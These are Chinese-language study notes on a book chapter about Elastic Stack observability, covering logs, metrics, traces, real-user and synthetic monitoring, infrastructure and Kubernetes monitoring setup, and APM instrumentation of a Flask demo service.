- 日志**可以是结构化的也可以是非结构化的，格式多样**（见第 6、7 章）。

**Metrics 回答不了"为什么"，Logs 能**（p327-328，核心论证）：

> 例：影响电商支付服务的故障场景**很容易被后端服务器指标反映出来** —— 你会看到**非 HTTP 2xx 响应码数量上升**，以及**已处理交易的平均与总金额下降**。
> **但你并不必然知道交易为什么会失败。**

```json
{
  "@timestamp": "2021-09-24T04:51:00Z",
  "service.name": "payment-processor",
  "type": "log",
  "service.version": "17.0.1",
  "event.kind": "checkout-log",
  "event.outcome": "success",
  "transaction.card_type": "visa",
  "transaction.amount": "30",
  "transaction.issuing_bank": "A big bank Inc."
}
```

```json
{
  "@timestamp": "2021-09-24T04:52:00Z",
  "service.name": "payment-processor",
  "type": "log",
  "service.version": "17.0.1",
  "event.kind": "checkout-log",
  "event.outcome": "failure",
  "transaction.card_type": "amex",
  "transaction.amount": "3000",
  "transaction.issuing_bank ": "Joe Bloe's bank",
  "transaction.failure.type": "Payment gateway error",
  "transaction.failure.reason": "Payment gateway took too long to respond to AMEX card request"
}
```

> [!note] 结论（p328）
> **失败交易的原因与性质可从日志事件中可用的上下文被清楚地理解**。工程师现在可以把**失败交易指标的上升**关联到**支付网关的一次潜在 outage，且它只影响一部分客户（本例为 AMEX 卡种）**。

> [!warning] 原文笔误（p328）
> 第二条日志中 `"transaction.issuing_bank "` **键名末尾多了一个空格**，与第一条日志的 `"transaction.issuing_bank"` 不一致。ECS 字段命名不应含尾随空格，属原文排版错误。

##### 11.2.3 Traces（p328）

- **Traces 捕获应用或服务内部的活跃情况**，在请求被调用与处理时采集。
- **通过对应用代码做埋点（instrumenting）来采集**，捕获的活动包括：
  1. **函数调用与栈追踪（stack traces）**
  2. **对外部组件或依赖的请求**（如外部 URL、数据库、云服务）
  3. **代码执行期间抛出的错误与异常**
  4. **对其他已埋点的下游服务的追踪调用（分布式追踪）**，**与实现各服务所用的技术或编程语言无关**

> [!note] 价值（p329）
> **Traces 给工程师一个端到端的视图**，看用户旅程**如何穿越多个独立服务**；**还提供对服务为何失败的洞察**，带有**代码级与依赖级的洞察**以快速理解并修复问题。
> 例：从支付处理服务采集的 trace 会**清楚地指示 `processAmex()` 函数超时**，导致一笔失败的交易。

> [!info] 建议复习原书图表：第 329 页 - 图 11.3 Visualization of a trace sample for the checkout service
> 核心结论：**trace 的价值在于"把一次用户请求在多服务间的调用链画出来，并定位到具体哪个函数/依赖慢或出错"**——这是 logs 和 metrics 都做不到的。

##### 11.2.4 Synthetic and real user monitoring（p329）

**定位**：**logs、metrics、traces 提供对应用内部的深度可见性**。**用户体验监控通过增加一个由外而内（outside-in）的视角来补充这种可观测性** —— **构建出色的服务归根结底是交付积极的用户体验。**

**Real User Monitoring（RUM）**（p330）：

- 用 **RUM agent**，你可借助关键指标理解应用在**客户端设备上的体验**：**页面加载延迟（time to the first byte）**、**DOM 渲染性能**、**前端错误**。
- RUM 还提供**你所服务的客户端设备类型、user agent 与人口统计特征**的洞察 —— 为**工程、测试与质量保证工作流**提供更多定性数据。

**Uptime monitoring vs Synthetic monitoring**（p330）：

- **Uptime monitoring 是由外而内视角的重要方面**（第 6 章已讲如何用 Heartbeat 配置 uptime 可用性监控）。
- **Synthetic monitoring 构建在 uptime monitoring 之上**，用于**掌握应用中关键工作流与功能的可用性**。

> [!note] 为什么光有 uptime 不够（p330，关键论证）
> 例：**监控电商支付服务的健康与可用性，只能告诉你该 API 是否可达、是否被认为健康**（从负载均衡或应用视角）。**它并不告诉你该 API 是否能成功处理你所接受的主要卡种的支付。**
>
> **Synthetic monitor 可被设置为周期性地像用户一样与你的应用交互**，走完并**完成你想监控的关键工作流**：例如**导航到你的商店 → 选择商品 → 进入结账 → 用 Visa、Mastercard、AMEX 三种卡完成购买**，以验证你的关键工作流。

> [!note] 三个收尾观点（p330-331）
> 1. 这种可见性让你能**观察、理解并响应环境中任何组件内的问题与变化**，并提供关于**关键业务工作流与客户触点**性能与可用性的定性数据。
> 2. **构建成熟的可观测性能力是一段旅程**，团队**可以随可见性不断增加而逐步获得收益**；它也是**一次思维方式的转变** —— **应用所有者需要让他们的应用变得可观测**，才能采取数据驱动的方式来运维弹性应用，同时保持并改善客户体验。
> 3. **OpenTelemetry 等项目**通过**用开源、厂商无关的框架与 SDK 标准化数据采集与埋点工作**，让构建可观测性能力更容易：`https://opentelemetry.io/docs/`
>    **Elastic Observability 工具对 OpenTelemetry 标准提供全面支持**：`https://www.elastic.co/guide/en/apm/guide/8.0/open-telemetry-elastic.html`

#### 11.3 Observing your environment（p331）

- **需要对整个环境与业务采取分层（layered） approach** 以实现全面的可观测性。**值得把你的架构与环境梳理出来，识别出需要观察的各个层次**；**这一过程通常从基础设施层开始**。
- **Beats 与 Elastic Agent integrations 可被用来开始采集可见性所需的数据**。Elastic 提供 integrations 页面供你搜索所用技术或厂商及对应的集成模块：`https://www.elastic.co/integrations`

> [!info] 建议复习原书图表：第 331 页 - 图 11.4 Illustration of the different layers and technology stacks in an environment
> 核心结论：环境通常包含**多层**（基础设施 → 平台 → 主机/OS → 软件 workload → 应用），**每层都需要各自的采集手段**；本章按这四层依次展开。

> [!note] 本章范围限定（p332）
> 本章**聚焦于为环境实现可观测性能力的概念与要求**，**不会给出配置本章提到的所有不同 integration 的分步指令**（配置方法见第 6、7 章）。
> 示例统一使用 **Recipe Search Service 演示应用**，它**可独立部署在虚拟机上，也可作为 Kubernetes 部署**。

##### 11.3.1 Infrastructure-level visibility（p332）

**起点**：**多数 workload 运行在团队需要维护与支持的 IT 基础设施上**。**能够观察基础设施的健康与性能是可见性的良好起点。**

**四类基础设施组件及其关键可见性点**（p332-334，必背）：

| 组件 | 关键可见性点 |
|---|---|
| **1. 裸金属、云计算与服务器虚拟化提供商** | ① **当前运行的实例/主机数量**；② **从基础设施或 hypervisor 视角的高层资源利用率**；③ **网络接口与数据传输速率**；④ **关于计算实例温度、健康与工作条件的高层指标** |
| **2. 存储集群** | ① **磁盘故障与可用性监控**；② **I/O 性能（读/写吞吐与延迟、I/O 等待时间与队列）**；③ **已消耗的总存储量与可用容量**；④ **健康与容错相关指标（RAID 健康、对象存储复制任务等）**；⑤ **存储集群的计算与网络相关指标**；⑥ **对对象存储发出的请求数与常见 object key**；⑦ **配额监控与强制执行** |
| **3. 网络监控** | ① **环境中各 VLAN 的 bytes in/out、包数量、故障的高层指标**；② **数据出向（egress）目的地的指标**；③ **环境中网络安全规则与访问控制列表的数量与变更监控**；④ **Netflow / VPC flow logs**（指示网络通信、源/目的主机、所用协议的高层元数据） |
| **4. 监控关键设备（appliances）** | ① **关键设备的健康与性能监控**；② **对组件所做的任何配置变更的审计日志**；③ **核心功能的请求日志或高层指标**（例：**反向代理**场景下，了解**收到的请求来源与数量、被请求的资源、服务的带宽、观测到的延迟**很有用） |

> [!note] 存储背景（p332）
> **实例附加存储通常昂贵且难以管理与扩展**；因此**常把存储容量集中池化并通过网络附加到实例（network-attached storage）**，以便按 workload 动态扩缩。**对象存储**是另一种常见方式，尤其在云原生场景：**AWS S3、Google Cloud Storage、Ceph、Minio** 是常见例子。

> [!note] 网络监控的价值与难点（p333）
> **基于网络的数据往往相对嘈杂、量大，但也能提供对问题的极佳洞察**。网络常是**任务关键的**（用户如何访问你的服务、各组件如何相互通信以服务请求等）。**间歇性的网络相关故障在测试中很难复现**，且可能只**降低一小部分用户的体验**，因此**难以检测与诊断**。
> 部分网络还可受益于**网络包分析**：可**在环境的 TAP 或 SPAN 端口上部署 Packetbeat 这类包解码 agent**，以理解与分析感兴趣的特定协议。例：**在放 web 服务器的 VLAN 中解码 HTTP 包**可帮你理解所服务的请求类型；**在敏感环境中解码 DNS** 可帮助解决"**DNS 协议被恶意软件用作隐蔽通信信道**"这类安全用例。

**怎么采集**（p334）：

- **本地虚拟化与计算平台通常提供 API 供监控平台采集指标** → 可用 **Elastic Stack 上的开箱即用 integration**，或**自定义 API 源 integration**去轮询基础设施提供商的指标 API。
- **在云平台上运行会让这个过程容易得多**，因为有成熟健壮的 API。**AWS、GCP、Azure 的 integration 在 Elastic Agent（与 Beats agent）上都可用**；**关键设备厂商的集成模块也常见于 Elastic integrations 页面**。

**示例：在 Elastic Agent 上配置 AWS 模块做基础设施监控**（p334-335）：

1. **在一台能访问 AWS API 的 AWS EC2 实例上**安装一个 **Fleet 托管的 Elastic Agent** 实例（安装配置见第 9 章）
2. **AWS 模块通过全球可用的 AWS API 采集数据**。**为 Elastic Agent 创建一个新的 IAM user 并生成 access key** 以向 AWS 认证。IAM 用户与凭据见：`https://docs.aws.amazon.com/IAM/latest/UserGuide/id_credentials_access-keys.html`
3. 向 agent 所注册的 policy **添加一个新 integration**，从集成目录里选 **AWS**
4. 在配置 UI 中填写 **Access Key ID** 与 **Secret Access Key**；**还可选择你想从 AWS 采集的不同类型的日志与指标**
5. **保存 integration**，让 Fleet 把变更部署到 Elastic Agent。几分钟后应能看到 **AWS 专属 dashboard** 填充数据

> [!info] 建议复习原书图表：第 335 页 - 图 11.5 Dashboard for AWS EC2 instance utilization；第 336 页 - 图 11.6 AWS usage details
> 核心结论：配置好 AWS 模块后，能看到 **EC2 实例利用率指标**与**账户中各 AWS 服务的使用详情**两个 dashboard。
>
> **IAM 权限**：指标数据源所需的 IAM 权限见 `https://docs.elastic.co/en/integrations/aws`
>
> **部署建议（p336）**：**采集 agent 可部署在集中指定的计算实例上**去轮询云及其他基础设施相关 API。**值得把这些 agent 按高可用考虑来部署，以确保对基础设施的监控不中断。**

##### 11.3.2 Platform-level visibility（p336）

**什么时候是"平台"而不是"基础设施"**：某些情况下，workload **在平台之上被消费或编排**，而**平台会把基础设施层细节抽象掉**，并为团队**提供一套标准化 API**，使他们易于部署与运行 workload。

**常见平台及其可观测性关键数据集**（p336-337，必背）：

| 平台 | 关键数据集 |
|---|---|
| **容器编排平台**（**Kubernetes**，自建或作为云服务如 **AWS EKS / GCP GKE**） | ① **运行在 K8s 上的 workload 产生的应用日志**；② **关键对象的概览（数量、健康、状态变更）**，包括 **deployments、pods、services、ingress controllers**；③ **关键组件的监控**，包括 **kubelet、API server、Proxy、scheduler service**；④ **平台依赖的监控**，包括 **K8s 上的 etcd 数据库** |
| **无服务器与托管计算平台**（**AWS Lambda、GCP App Engine、AWS Elastic Beanstalk**） | ① **函数调用与结果指标**（按函数随时间计的调用计数、成功与错误响应）；② **执行指标**，包括**按函数的执行时间、并发数、总执行时间**；③ **函数延迟、限流与性能指标**（**冷启动指标、平均吞吐、资源消耗**等）；④ **运行函数产生的日志（stdout 与 stderr）**；⑤ **来自代码与依赖埋点的指标**；⑥ **按 commit hash 打标的数据点，以及区分不同构建/部署版本的能力** |
| **特定 workload 编排平台** | 如 **Elastic Cloud Enterprise（ECE）**用于运行 Elastic 部署，**Confluent Platform** 用于运行 Confluent Kafka 等 |

> [!note] 平台可观测的主要途径与例外（p337）
> **观察平台的主要方式一般是通过它们提供或暴露的 API**，但**某些平台可能需要 add-on 才能埋点并采集正确的指标**。
> **Kubernetes 就是这样一个例子**：**`kube-state-metrics` add-on 会监视底层 Kubernetes API 与事件，生成对可观测性有意义的指标**。项目与安装说明：`https://github.com/kubernetes/kube-state-metrics`
> **【重要】Elastic Agent 的 Kubernetes 模块需要 `kube-state-metrics` 被正确配置才能工作。** 这类依赖会在 integration 配置页面上注明。

**示例：配置 Elastic Agent 的 Kubernetes 模块观察 K8s 平台**（p338-339）：

```bash
# 1. 进入代码仓库的 Chapter11/k8s 目录

# 2. 在 K8s 集群上安装 kube-state-metrics
kubectl apply -f kube-state-metrics/standard/

# 3. 以 DaemonSet 形式部署 Elastic Agent
#    编辑 elastic-agent-managed-kubernetes.yaml，
#    把 FLEET_URL 与 FLEET_ENROLLMENT_TOKEN 换成你 Kibana 实例里的值
kubectl apply -f elastic-agent-managed-kubernetes.yaml
```

> 应能看到 **Elastic Agent 实例运行在 K8s 集群的每个 worker node 上**。**你可按需要把这些 agent 分配到一个专门的 Kubernetes Fleet policy。**

4. **用 Fleet UI 添加 Kubernetes 模块配置数据采集**：点一个 agent policy → **Add integration** → 搜索 **Kubernetes** integration 并配置 → 保存，**Fleet 会把更新后的配置部署到 agent**

> [!info] 建议复习原书图表：第 338 页 - 图 11.7 Agents enrolled with Fleet；第 339 页 - 图 11.8 Configuration options for the Kubernetes integration；第 340 页 - 图 11.9 Dashboard showing Kubernetes cluster metrics；第 341 页 - 图 11.10 Infrastructure app on Kibana showing Kubernetes pods in the environment
> 核心结论：**Elastic Agent 以 DaemonSet 部署 → 每个 worker node 一个实例 → 由 Fleet 统一配置**，这是 K8s 可观测的标准范式；**Metrics inventory UI 还能展示 K8s pod 的高层指标并支持下钻排查**。

**多地/多云消费平台服务时的额外考虑**（p341-342，2 条）：

1. **采集 agent 应部署在每个 region 与 provider 的多个故障域或可用区中**，以保证采集的韧性。
2. **数据应被打标并富化上含云或基础设施提供商详情的元数据**，以便轻松聚合、关联与可视化。**Elastic Agent 能推断云提供商、region、可用区与实例类型。**

> [!note] 关键收尾（p342）
> **来自不同云/基础设施提供商的数据应被归一化到一个共同的 schema 或数据模型中**，以便在调查时统一搜索与关联。
> **Elastic Agent 会在摄入时自动把数据转换为符合 ECS（Elastic Common Schema）的形式。**

##### 11.3.3 Host- and operating system-level visibility（p342）

**为什么这层容易做**：**操作系统通常产生并暴露大量对监控与可观测性有用的洞察**；而且**操作系统种类主要就那么几种**，因此采集与理解这些数据**相对快速且容易**。

**用 System integration 模块在主机 OS 上安装 Elastic Agent 可获得**（p342）：

1. **从 Linux 实例上 `/var/log/` 目录采集常见系统服务（如 auth、syslog、audit 日志）的日志**
2. **Windows 实例上的常见日志事件**，如 **application、security、system 日志**
3. **OS 指标**：**CPU 利用率、磁盘 I/O、文件系统利用率（按挂载点/分区）、系统负载、内存利用率、网络活动、主机上运行的进程、以及 socket 活动**

**System 模块（通用基础）vs OS 专属模块（更深可见性）**（p343）：

| 模块 | 额外采集内容 |
|---|---|
| **Linux 模块** | **RAID 指标、systemd service 指标、内存指标（含 paging 与 cache 详情）** |
| **Windows 模块** | 从**更多 Windows 事件通道**（如 **Forwarded、PowerShell、Sysmon**）采集日志；还可采集 **Perform 与 Windows Service 指标** |

> [!note] 启用策略（p343）
> **System 模块在所有主机上提供一致的基础水平**；**OS 专属模块在需要的地方提供更深入的可见性**。
> **是否启用 OS 专属模块，取决于所需的可见性、被监控环境/主机的敏感性、以及 Elastic Stack 上用于采集与分析的可用容量。**
> System 模块的安装配置见第 9 章。

> [!info] 建议复习原书图表：第 342 页 - 图 11.11 Dashboard showing host- and OS-level metrics；第 343 页 - 图 11.12 Dashboard for Linux-specific data
> 核心结论：**"System 模块打底 + OS 专属模块按需加深"是主机可观测的分层策略**；两个 dashboard 分别展示通用主机/OS 指标与 Linux 专属数据。

##### 11.3.4 Monitoring your software workloads（p344）

**为什么还需要这一层**：**监控机器上运行的一些现成或预打包软件，是端到端可观测性的另一个重要层**。**虽然 OS 级指标能给出关于资源利用率与应用行为的高层可见性，但应用级指标往往能加入多得多的、 workload 专属的上下文。**

**以 Recipe Search Service 静态站点前端为例**（p344）：System 模块已提供对主机资源利用率与进程/线程级活动的不错可见性。但对**调查延迟问题或间歇性故障**的 SRE 而言，有用的还包括：

1. **已服务/被丢弃的请求数**
2. **web server 上的并发网络连接/文件句柄**
3. **HTTP 2xx、4xx、5xx 请求随时间的分布**
4. **web server 上被访问资源的分布**
5. **进入请求的来源（source/origin）**
6. **每个被服务请求的平均延迟**

> [!note] 解法（p344）
> **利用为所讨论 workload 或组件设计的模块/integration，就能带来这个层级的信息。**
> Nginx 模块的配置见第 9 章。

**端到端可观测性常要监控的软件 workload**（p344-345）：

- **数据库与通用数据存储**（自建与云托管）
- **消息队列与事件流平台**
- **缓存与速度层组件**
- **搜索引擎**
- **容器化技术**
- **Web 与应用服务器**
- **源码控制与代码管理服务**
- **基于 SaaS 的云服务**（含对象存储服务与通知服务）
- **基于 SaaS 的业务服务**（含 CRM、文件共享与生产力平台）

**对"关键依赖组件"应采集的关键数据点**（p345）：多数用例都有**对某个组件管理、持久化和检索信息或应用状态的下游依赖**。从这类**关键依赖组件**采集上下文信息会为可观测性能力**增加大量价值**：

1. **请求吞吐与延迟**
2. **热点资源或查询路径**
3. **组件的健康与完整性**
4. **容量与预测增长**
5. **随时间变化的配置变更**

> [!info] 建议复习原书图表：第 345 页 - 图 11.13 Dashboard for AWS RDS metrics；第 346 页 - 图 11.14 Dashboard for Kafka cluster metrics
> 核心结论：**AWS RDS（MySQL 关系型数据库实例）指标**与**用 Kafka 模块采集的 Kafka topic 与 broker 指标**两个 dashboard，体现了"**关键依赖组件也要纳入可观测**"。

**用采集到的各类数据集，工程师应能回答的问题**（p346，7 条，建议当 checklist 背）：

1. **核心生命体征（CPU、内存、I/O 等）是否正常、是否在运行于主机上的 workload 的基线之内？**
2. **我的上游/下游依赖是否健康、是否按预期配置？**
3. **资源利用率与可用性是否有明显差异？是否有任何变更（有意或无意）可能导致这些差异？**
4. **哪类活动/任务消耗了我最多的资源？**
5. **主机之间如何交互？这种行为是否有明显变化？**
6. **是否有足够容量处理 workload 与平台的预测增长率？**
7. **环境中是否有任何可能导致服务中断的东西？当前有什么需要人工关注？**

> [!note] 落地手段（p346）
> **构建可观测性能力的一部分工作，是投入构建适合你环境的可视化、告警与调查工作流。**
> **Elastic Stack 上的分析特性 —— dashboards、alerting rules、anomaly detection jobs、以及 data frame transforms（前面章节已探讨）——可与采集到的数据一起用于构建可观测性用例**，并帮助回答上述许多问题。

##### 11.3.5 Leveraging out-of-the-box content for observability data（p347）

- **Elastic Agent 上多数 integration 模块都自带开箱即用的 dashboard**，团队可立即用于可观测性用例。**当一个 integration 模块在 Fleet policy 上被启用时，这些开箱即用内容会被自动安装与配置。**
- **某些 integration 还自带预配置的告警、ML 与 data frame transform job。**

**启用开箱即用 ML job 的步骤**（p347-348）：

1. 导航到 Kibana **Machine Learning app → Anomaly Detection 标签** → **Create job**
2. 选择你想分析的 **index pattern**。**选 `logs*` index pattern 可看到针对日志数据的开箱即用 job**
3. 你会看到**一系列预配置 ML job 选项**（取决于你 logs index pattern 里可用的数据源）；**也可创建自己的自定义 job**（见第 5 章）
4. 选 **`Security: Authentication`** job 可看到**用于检测认证日志异常的全部预配置 job** → **Create job** 创建并运行该内容
5. 几分钟后应能在 ML app 上看到 **job 成功运行及检测到的任何异常**

> [!info] 建议复习原书图表：第 347 页 - 图 11.15 Out-of-the-box machine learning job types for log data；第 348 页 - 图 11.16 List of machine learning jobs for authentication logs
> 核心结论：**"装 integration 就送 dashboard + ML job + 告警"** 是 Elastic 可观测性的核心卖点——**能力成熟度可以靠"多装几个 integration"线性提升**。

#### 11.4 Instrumenting your application performance（p348）

**为什么还需要 APM**：**日志与指标提供了对环境各组件的良好可见性**。而**埋点应用性能（尤其对你自己开发与维护的应用）**，是**在通往端到端可观测性之路上引入更多数据与上下文**的好办法。
**APM 通过在你代码实时执行时采集 traces 来工作**；**这些数据可与来自应用的日志和指标相关联**，帮助工程师在诊断问题时回答广泛的问题。

**APM 的工作链路**（p349，必背）：

1. **Traces 通过把 APM agent 作为应用代码的一部分运行来采集**。不同语言与框架有各自对应的 APM agent：`https://www.elastic.co/guide/en/apm/agent/index.html`
2. **采集到的 trace 被发送到 APM server 做处理与富化，然后才在 ES 上被索引。**
   **使用一个中间层 APM server 的好处**：**转换与处理集中发生，而不是在 agent 上**；同时**提供了隔离连接与扩展吞吐的能力**。
   APM server 配置：`https://www.elastic.co/guide/en/apm/guide/8.0/getting-started-apm-server.html`

**Elastic APM 数据的四大分类**（p349，必背）：

| 类别 | 定义 |
|---|---|
| **Spans** | **记录特定代码路径从开始到结束的单个活动单元**。**Span 可以有父 span 或子 span**，表示代码执行上下文中的**事件层级** |
| **Transactions** | **一种特殊类型的 span**，描述应用中的**高层事件**。**Transaction 可用于把相关 span 逻辑分组，并映射到应用功能** |
| **Errors** | **捕获并记录应用代码中的异常**，以辅助监控与排障 |
| **Metrics** | **通过采集基础主机级指标**（含**系统资源利用率与进程元数据**）来**补充 trace 数据** |

**所有 APM 数据都会被富化上额外信息**（p349）：

1. **服务名与版本**
2. **时间戳、云提供商、以及 agent 的语言/框架元数据**
3. **分布式 trace ID**，指示**跨多个不同服务的用户活动**
4. **按 APM agent 配置添加的额外自定义字段**

##### 11.4.1 Configuring APM to instrument your code（p350）

**APM agent 一般作为应用代码的一部分来配置**，具体做法因服务所用的语言与框架而异。本节以 **Recipe Search Service 后端服务（Python 3 + Flask 框架）**为例。

> [!note] 示例架构（p350）
> **API server 把从前端网页收到的请求代理到后端 ES 集群，同时处理到集群的认证。**
> **为演示目的，部署了一个有问题的 API 版本（`recipe-search-service-bad-api-server`）来制造"有趣的" APM trace 供你调查。**

**Step 1 —— 文件清单**（`Chapter11/k8s/bad-api-server`）：

| 文件 | 作用 |
|---|---|
| **`server.py`** | API server 的应用源码（含 APM agent 配置） |
| **`requirements.txt`** | 应用的所有 Python 依赖 |
| **`Dockerfile`** | 用于构建服务 Docker 镜像 |
| **`server-deployment.yaml`** | 部署该服务的 Kubernetes 配置 |
| **`server-ingress.yaml`** | 定义供用户访问该服务的 Kubernetes Ingress controller |

**Step 2 —— APM agent 的最小配置**（p350）：

```python
app.config['ELASTIC_APM'] = {
    'SERVICE_NAME': 'recipe-search-service',
    'SERVER_URL': os.getenv("apm_server_url"),
    'SECRET_TOKEN': os.getenv("apm_server_password"),
    'ENVIRONMENT': os.getenv("apm_env")
}
```

**最低限度需配置 4 项**：**服务名、APM server URL、用于认证的 secret token、以及应用部署所在的环境**。
（APM server 与后端 ES 集群的连接信息来自环境变量。）

> [!note] 自动埋点（p351）
> **由于使用 Flask，APM agent 可自动埋点一系列活动**，包括 **transaction 详情**与**对其他资源（如后端 ES 集群）的 HTTP 请求**。
> 自动埋点支持：`https://www.elastic.co/guide/en/apm/agent/python/current/supported-technologies.html#automatic-instrumentation`
> Python agent 的 Flask 配置：`https://www.elastic.co/guide/en/apm/agent/python/current/flask-support.html`

**Step 3 —— 自定义埋点**（p351）：自动埋点方便上手，但**你也可灵活定制 trace 的记录方式**：

| 能力 | 函数 | 位置 |
|---|---|---|
| **设置或覆盖 transaction 名** | **`elasticapm.set_transaction_name()`** | `server.py` **第 38 行** |
| **添加额外的自定义上下文字段** | **`elasticapm.set_custom_context()`** | `server.py` **第 41 行** |

自定义埋点 API：`https://www.elastic.co/guide/en/apm/agent/python/current/api.html`

**Step 4 —— `server-deployment.yaml` 声明的 4 类 K8s 资源**（p351-352）：

| # | 资源 | 说明 |
|---|---|---|
| **A** | **Secret** | 存储 **APM server 与 ES 集群连接信息**。**secret 的值必须按 K8s Secret 规范以 base64 编码**：`https://kubernetes.io/docs/concepts/configuration/secret/`。<br>编码命令：**`echo -n <value> \| base64`** —— **填入 6 个 secret 的 base64 值并保存文件** |
| **B** | **Deployment** | 运行 API Server。**上面创建的 secret 作为环境变量挂载**（见 `server-deployment.yaml` 第 45 行）：`https://kubernetes.io/docs/concepts/workloads/controllers/deployment/` |
| **C** | **Service** | 把 API server 暴露为一个网络服务供用户访问：`https://kubernetes.io/docs/concepts/services-networking/service/` |
| **D** | **Ingress controller** | 把服务暴露为 HTTP 服务，提供**访问控制、负载均衡配置、SSL 设置管理**等功能：`https://kubernetes.io/docs/concepts/services-networking/ingress/` |

**Step 5-7 —— 部署与验证**（p352-353）：

```bash
kubectl apply -f k8s/bad-api-server/server-deployment.yaml   # 部署 bad-api-server
kubectl apply -f k8s/static-site/static-site.yaml             # 部署静态前端

kubectl get deployments    # 确认 API server 与 static site 的 deployment 可用且 ready
kubectl get services       # 确认各 deployment 的 service 可用
kubectl get ingress        # 确认各 service 的 ingress controller 已创建
```

导航到 **`site-ingress` 资源的地址**即可看到 Recipe Search Service 前端。

**Step 8 —— 前端配置**（p353）：由于前端是以**预打包容器镜像**形式发布的，**需要配置连接后端 API server 以及 Elastic APM server 的值**：

- **Backend API Server 字段** → 填 **`api-ingress` ingress controller 的地址**
- **Elastic APM Server URL 字段** → 填 **你的 Elastic APM server 实例的 URL**

点 **Update** 应用配置 → 之后就能在用演示应用搜索食谱的同时**采集真实用户监控（RUM）信息**。

> [!info] 建议复习原书图表：第 353 页 - 图 11.17 Recipe Search Service demo application frontend
> 核心结论：**前端是一个"预打包镜像 + 运行时注入配置"的形态**，这决定了它必须靠 UI 上的两个字段来指向后端 —— 这是容器化前端部署的常见模式。

**用几分钟产生流量后，APM 数据就应出现在 Kibana 的 APM app 上。**

##### 11.4.2 在 Kibana APM app 上分析（p354-359）

**Services 列表页**（p354）：

- 导航到 **APM app → Services 标签**，应能看到 **`recipe-search-service`** 出现在被监控服务列表中。
- 可快速获取高层信息：**延迟、请求吞吐、失败 transaction 的比例**。
- **服务健康度由在 APM 数据上运行的异常检测 job 决定**；**若观测到异常行为会显示警告**。

> [!info] 建议复习原书图表：第 354 页 - 图 11.18 List of APM services；图 11.19 Service overview for recipe-search-service
> 核心结论：服务概览页展示**服务延迟随时间变化、吞吐、以及 top transactions（及其对服务延迟的影响）**。
> **服务名旁边的图标**指示 **APM agent 语言、所用编排技术、以及服务运行的云平台**。**UI 还能把指标与历史时间段对比**，使工程师能用历史数据建立行为基线。

**失败与错误**（p355）：

- 页面更下方能看到**失败 transaction 以及代码中发生的错误**的更多信息。
- **`bad-api-server` 容器镜像没有模拟失败场景，但会间歇性抛异常。** 工程师可**深入查看失败的 transaction 或代码中的异常**，以理解服务中错误**何时以及为何**发生。
- 界面还给出**transaction 中时间花在哪里的概览**，并**识别并展示所有服务依赖**，以便轻松理解对服务性能的影响。本例中**该服务的三个依赖都是基于 web 的资源**；其他受支持依赖还包括**数据库/数据存储、云服务、模板引擎**。

**深入单个 transaction**（p356-357）：

- 从概览页**点击一个 transaction 名**即可下钻。本章示例展示的是**对后端 ES 集群上 recipes 索引的所有 POST 请求**的聚焦视图：**平均延迟、吞吐/失败率、时间分布**。
- **工程师还可切换指标以查看 95th 与 99th 百分位指标**，以理解服务中一些**边缘情况的性能问题**。
- **用户还能看到当前周期内请求延迟的分布**。
- **对工程师极其有用的一个特性：可以查看某个 transaction 的完整 trace sample**，以理解被采样 transaction 中**事件的确切顺序**。**潜在错误的 transaction 会被自动高亮**以供分析。

**案例还原**（p357）：

> 工程师可以清楚看到：**对后端 ES 集群的请求**与**尝试连接 `recipe-search-service.com` 之间有一个很大的延迟，并导致错误**。
> 工程师会看到**所观测错误的完整摘录**，以帮助他们快速理解潜在问题。还会呈现上下文信息：**错误发生在哪个 transaction 期间、浏览器版本、以及错误随时间的分布**。**还会显示栈追踪，以及错误发生所在的那行代码。**
>
> **推论**：**由于该域名不存在，应用无法解析该 DNS 名称，从而抛出异常**。随后观察到**一次到 `google.com` 的成功请求**，然后 transaction 才完成。**整个 transaction 耗时超过 6,600 毫秒。**

**正常 transaction 的对照**（p358）：

- **正常工作的 transaction 的 trace sample**：服务**只向后端的 ES 集群发一个 POST 请求就返回**，耗时**大幅更小（< 1,000 ms）**。
- 工程师可据此**用延迟分布与 trace sample 推断出一小部分 transaction 发生了故障**。

**自动异常检测**（p358）：

- **异常检测 job 会在 trace 数据上自动运行**，以识别并凸现任何潜在问题。
- 点屏幕顶部的 **Anomaly detection** 按钮即可看到为该服务识别出的异常。
- **Anomaly explorer UI 显示了在 `bad-api-server` 数据中识别出的一个异常**，指示**一个潜在故障的 transaction**：**该 job 识别到一次 transaction 耗时比该服务的典型 transaction 高出 100 倍以上**，供工程师进一步调查。

**Service Map**（p358-359）：

- **Service map** 让用户理解**其服务如何与依赖及其他已埋点服务（可能运行在不同编程语言与框架上）交互**。
- 本例中 **service map 显示了 `recipe-search-service` 应用访问的 7 个基于 web 的资源**。

**分布式追踪**（p359）：Elastic APM 支持分布式追踪，帮助工程师理解并上下文化**环境中多个不同服务之间的用户交互**。配置见：`https://www.elastic.co/guide/en/apm/guide/8.0/distributed-tracing.html`

**验证修复效果**（p359-360）：

```bash
# 部署修复版 API server（去掉间歇性故障），记得先按需更新 secret 值
kubectl apply -f k8s/api-server/server-deployment.yaml
```

到前端站点用几分钟以产生更多 APM 数据 → 应注意到**应用的响应时间好得多**。**95th 百分位延迟在修复部署的时间点附近出现大幅下降**。
用 UI 调查新版本服务的其他方面 —— **注意新版本不再抛错，且应访问更少的依赖**。

> [!info] 建议复习原书图表：第 355 页 - 图 11.20 Failures and errors for recipe-search-service；第 356 页 - 图 11.21 Transaction overview for recipe search requests；第 357 页 - 图 11.22 Captured exception and error details；图 11.23 Latency distribution and trace sample for an erroneous transaction；第 358 页 - 图 11.24 Trace sample for a properly functioning transaction；图 11.25 Anomaly explorer view of potential issues in the service；第 359 页 - 图 11.26 Service and dependency map for recipe-search-service；第 360 页 - 图 11.27 95th percentile latency before and after rolling out the fixed version of the API server
> 核心结论：**APM 的完整调查链是 "Services 列表（发现异常服务）→ 服务概览（延迟/吞吐/失败率）→ Transaction 下钻（95/99 分位）→ Trace sample（定位到具体调用与代码行）→ 修复 → 对比验证"**。

##### 11.4.3 Adding real user monitoring to your application（p360）

- **RUM JavaScript agent 被打包进静态 HTML 网页**，为你的 trace 带来**面向客户端的视图**。
- **该 agent 需要的配置极少，且可被加到任何网页（无论框架或技术）**。
  配置与打包：`https://www.elastic.co/guide/en/apm/agent/rum-js/5.x/intro.html`

> [!info] 建议复习原书图表：第 360 页 - 图 11.28 User Experience dashboard for the Recipe Search Service frontend
> 核心结论：**User Experience dashboard 可视化来自浏览器的一些关键指标**：**页面加载时间、内容渲染指标、以及按地理位置/浏览器/操作系统分解的客户端构成**。

##### 11.4.4 Monitoring application functionality with synthetics（p361）

**回顾与递进**（p361）：

